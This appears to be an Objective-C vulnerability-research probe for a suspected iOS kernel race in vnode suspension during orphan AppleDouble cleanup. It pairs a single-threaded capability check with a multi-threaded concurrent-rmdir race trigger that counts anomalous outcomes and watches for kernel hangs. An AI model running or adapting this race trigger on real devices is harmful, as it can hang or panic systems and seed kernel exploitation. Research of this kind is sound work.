// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set.
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky. Every epoch rebuilds D with "._*" files, then
//                      N worker threads are released together to call
//                      rmdir(D) concurrently. Records per-epoch outcomes
//                      (0 / ENOTEMPTY / EBUSY / ENOENT / other), counts
//                      epochs where >= 2 rmdir() calls returned 0 (two
//                      threads completed the orphan cleanup concurrently),
//                      epoch latency (27.3 EBUSY retry sleeps ~1 tick) and
//                      flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky race probe: concurrent rmdir(2) on the same directory -----------

#define VNL_WORKERS       6
#define VNL_ORPHANS       32
#define VNL_MAX_SECS      25
#define VNL_MAX_EPOCHS    500000
#define VNL_DONE_TIMEOUT  2.0

static char g_vnl_dir[PATH_MAX];
static char g_vnl_parent[PATH_MAX];

static atomic_int g_vnl_stop;
static atomic_int g_vnl_go;          // epoch number released to workers
static atomic_int g_vnl_done;        // workers finished in current epoch
static atomic_int g_vnl_epoch_ok;
static atomic_int g_vnl_epoch_enotempty;
static atomic_int g_vnl_epoch_ebusy;
static atomic_int g_vnl_epoch_enoent;
static atomic_int g_vnl_epoch_other;
static atomic_int g_vnl_tot_ok;
static atomic_int g_vnl_tot_enotempty;
static atomic_int g_vnl_tot_ebusy;
static atomic_int g_vnl_tot_enoent;
static atomic_int g_vnl_tot_other;
static atomic_int g_vnl_epochs;
static atomic_int g_vnl_multi_ok_epochs;   // epochs with >= 2 rmdir() returning 0
static atomic_int g_vnl_slow_epochs;       // epochs slower than 5 ms
static atomic_int g_vnl_multi_logged;

static void *vnl_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_vnl_go);
        if (g == last) {
            if (atomic_load(&g_vnl_stop)) break;
            usleep(50);
            continue;
        }
        last = g;
        errno = 0;
        int rr = rmdir(g_vnl_dir);
        int ee = errno;
        if (rr == 0) {
            atomic_fetch_add(&g_vnl_epoch_ok, 1);
            atomic_fetch_add(&g_vnl_tot_ok, 1);
        } else if (ee == ENOTEMPTY) {
            atomic_fetch_add(&g_vnl_epoch_enotempty, 1);
            atomic_fetch_add(&g_vnl_tot_enotempty, 1);
        } else if (ee == EBUSY) {
            atomic_fetch_add(&g_vnl_epoch_ebusy, 1);
            atomic_fetch_add(&g_vnl_tot_ebusy, 1);
        } else if (ee == ENOENT) {
            atomic_fetch_add(&g_vnl_epoch_enoent, 1);
            atomic_fetch_add(&g_vnl_tot_enoent, 1);
        } else {
            atomic_fetch_add(&g_vnl_epoch_other, 1);
            atomic_fetch_add(&g_vnl_tot_other, 1);
        }
        atomic_fetch_add(&g_vnl_done, 1);
    }
    return NULL;
}

void ProbeVNLinkRace(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink-race: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_race"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    strlcpy(g_vnl_parent, base.UTF8String, sizeof g_vnl_parent);
    snprintf(g_vnl_dir, sizeof g_vnl_dir, "%s/d", g_vnl_parent);

    atomic_store(&g_vnl_stop, 0);
    atomic_store(&g_vnl_go, 0);
    atomic_store(&g_vnl_done, 0);
    atomic_store(&g_vnl_epoch_ok, 0);
    atomic_store(&g_vnl_epoch_enotempty, 0);
    atomic_store(&g_vnl_epoch_ebusy, 0);
    atomic_store(&g_vnl_epoch_enoent, 0);
    atomic_store(&g_vnl_epoch_other, 0);
    atomic_store(&g_vnl_tot_ok, 0);
    atomic_store(&g_vnl_tot_enotempty, 0);
    atomic_store(&g_vnl_tot_ebusy, 0);
    atomic_store(&g_vnl_tot_enoent, 0);
    atomic_store(&g_vnl_tot_other, 0);
    atomic_store(&g_vnl_epochs, 0);
    atomic_store(&g_vnl_multi_ok_epochs, 0);
    atomic_store(&g_vnl_slow_epochs, 0);
    atomic_store(&g_vnl_multi_logged, 0);

    [[ProbeLog shared] log:@"vnlink-race: start concurrent-rmdir workers=%d orphans=%d max=%ds",
        VNL_WORKERS, VNL_ORPHANS, VNL_MAX_SECS];
    [[ProbeLog shared] log:@"vnlink-race: hypothesis: old vnode_suspend returns 0 when v_owner!=NULL -> 2+ rmdir() can clean the same dir concurrently"];

    pthread_t th[VNL_WORKERS];
    int started = 0;
    for (int i = 0; i < VNL_WORKERS; i++) {
        if (pthread_create(&th[i], NULL, vnl_worker, NULL) == 0) started++;
    }
    if (started == 0) { [[ProbeLog shared] log:@"vnlink-race: no worker thread created"]; return; }
    [[ProbeLog shared] log:@"vnlink-race: %d workers created", started];

    double t_start = vnl_now();
    double t_last_log = t_start;
    int epoch = 0, aborted = 0;
    double slow_sum_us = 0.0;

    while (!atomic_load(&g_vnl_stop)) {
        double now = vnl_now();
        if (now - t_start >= VNL_MAX_SECS || epoch >= VNL_MAX_EPOCHS) break;

        // rebuild directory with only "._*" entries
        mkdir(g_vnl_dir, 0700);
        vnl_fill_orphans(g_vnl_dir, VNL_ORPHANS);

        atomic_store(&g_vnl_epoch_ok, 0);
        atomic_store(&g_vnl_epoch_enotempty, 0);
        atomic_store(&g_vnl_epoch_ebusy, 0);
        atomic_store(&g_vnl_epoch_enoent, 0);
        atomic_store(&g_vnl_epoch_other, 0);
        atomic_store(&g_vnl_done, 0);

        epoch++;
        double t_go = vnl_now();
        atomic_store(&g_vnl_go, epoch);     // release all workers together

        int done = 0;
        while ((done = atomic_load(&g_vnl_done)) < started &&
               (vnl_now() - t_go) < VNL_DONE_TIMEOUT) {
            usleep(100);
        }
        double dur_us = (vnl_now() - t_go) * 1e6;
        if (done < started) {
            [[ProbeLog shared] log:@"vnlink-race: STALL epoch=%d done=%d/%d after %.1fs (possible vnode lock hang / panic-in-progress)",
                epoch, done, started, VNL_DONE_TIMEOUT];
            aborted = 1;
            break;
        }
        atomic_fetch_add(&g_vnl_epochs, 1);
        int eok = atomic_load(&g_vnl_epoch_ok);
        if (dur_us > 5000.0) {
            atomic_fetch_add(&g_vnl_slow_epochs, 1);
            slow_sum_us += dur_us;
        }
        if (eok >= 2) {
            atomic_fetch_add(&g_vnl_multi_ok_epochs, 1);
            if (atomic_fetch_add(&g_vnl_multi_logged, 1) < 20) {
                [[ProbeLog shared] log:@"vnlink-race: MULTI-RMDIR-OK epoch=%d ok=%d enotempty=%d ebusy=%d enoent=%d other=%d dur=%.0fus  <-- >=2 rmdir returned 0 (concurrent orphan cleanup)",
                    epoch, eok,
                    atomic_load(&g_vnl_epoch_enotempty), atomic_load(&g_vnl_epoch_ebusy),
                    atomic_load(&g_vnl_epoch_enoent), atomic_load(&g_vnl_epoch_other), dur_us];
            }
        }

        if (access(g_vnl_dir, F_OK) == 0) {
            vnl_wipe_orphans(g_vnl_dir, VNL_ORPHANS);
        }

        double tl = vnl_now();
        if (tl - t_last_log >= 5.0) {
            t_last_log = tl;
            [[ProbeLog shared] log:@"vnlink-race: t=%.0fs epoch=%d tot{ok=%d,enotempty=%d,ebusy=%d,enoent=%d,other=%d} multi_ok_epochs=%d slow_epochs=%d last_dur=%.0fus",
                tl - t_start, epoch,
                atomic_load(&g_vnl_tot_ok), atomic_load(&g_vnl_tot_enotempty),
                atomic_load(&g_vnl_tot_ebusy), atomic_load(&g_vnl_tot_enoent),
                atomic_load(&g_vnl_tot_other),
                atomic_load(&g_vnl_multi_ok_epochs), atomic_load(&g_vnl_slow_epochs), dur_us];
        }
    }

    atomic_store(&g_vnl_stop, 1);
    atomic_store(&g_vnl_go, epoch + 1);
    if (!aborted) {
        for (int i = 0; i < started; i++) pthread_join(th[i], NULL);
    } else {
        [[ProbeLog shared] log:@"vnlink-race: stall path - not joining stuck threads; returning to queue"];
    }

    [[ProbeLog shared] log:@"vnlink-race: done epochs=%d tot{ok=%d,enotempty=%d,ebusy=%d,enoent=%d,other=%d} multi_ok_epochs=%d slow_epochs=%d avg_slow_us=%.0f aborted=%d",
        epoch,
        atomic_load(&g_vnl_tot_ok), atomic_load(&g_vnl_tot_enotempty),
        atomic_load(&g_vnl_tot_ebusy), atomic_load(&g_vnl_tot_enoent),
        atomic_load(&g_vnl_tot_other),
        atomic_load(&g_vnl_multi_ok_epochs), atomic_load(&g_vnl_slow_epochs),
        atomic_load(&g_vnl_slow_epochs) ? slow_sum_us / atomic_load(&g_vnl_slow_epochs) : 0.0,
        aborted];
    [fm removeItemAtPath:base error:nil];
}
